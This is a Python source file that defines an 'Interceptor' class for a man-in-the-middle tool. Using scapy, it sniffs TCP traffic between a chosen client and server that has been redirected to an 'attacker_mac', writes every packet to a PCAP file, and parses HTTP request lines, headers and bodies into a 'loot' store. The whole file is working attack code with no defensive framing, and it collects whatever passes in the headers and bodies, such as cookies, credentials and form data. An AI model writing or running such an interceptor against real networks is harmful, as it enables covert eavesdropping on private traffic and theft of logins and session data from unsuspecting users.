from scapy.all import AsyncSniffer, IP, Raw, conf
from scapy.utils import PcapWriter

class Interceptor:
    def __init__(self, client_ip, server_ip, attacker_mac, loot_store, iface=None):
        self.iface = iface or conf.iface
        self.loot = loot_store
        self.filter = f"tcp and ether dst {attacker_mac} and host {client_ip} and host {server_ip}"
        self.writer = PcapWriter(str(self.loot.pcap_path), append=True, sync=True)
        self.sniffer = AsyncSniffer(
            iface=self.iface,
            filter=self.filter,
            prn=self._handle_packet,
            store=False
        )

    def _handle_packet(self, pkt):
        self.writer.write(pkt)

        if not (pkt.haslayer(Raw) and pkt.haslayer(IP)):
            return

        raw_text = pkt[Raw].load.decode(errors="ignore")
        if "\r\n\r\n" not in raw_text:
            return

        head, body = raw_text.split("\r\n\r\n", 1)
        lines = head.split("\r\n")
        first_line = lines[0]

        if any(first_line.startswith(m) for m in ("GET ", "POST ", "PUT ", "DELETE ", "HTTP/")):
            headers = {}
            for line in lines[1:]:
                if ": " in line:
                    k, v = line.split(": ", 1)
                    headers[k] = v
            self.loot.record_http(pkt[IP].src, pkt[IP].dst, first_line, headers, body.strip())

    def start(self):
        self.loot.log(f"Interceptor active ({self.filter})")
        self.sniffer.start()

    def stop(self):
        self.sniffer.stop()
        self.writer.close()
        self.loot.log(f"Raw PCAP finalized -> {self.loot.pcap_path}")
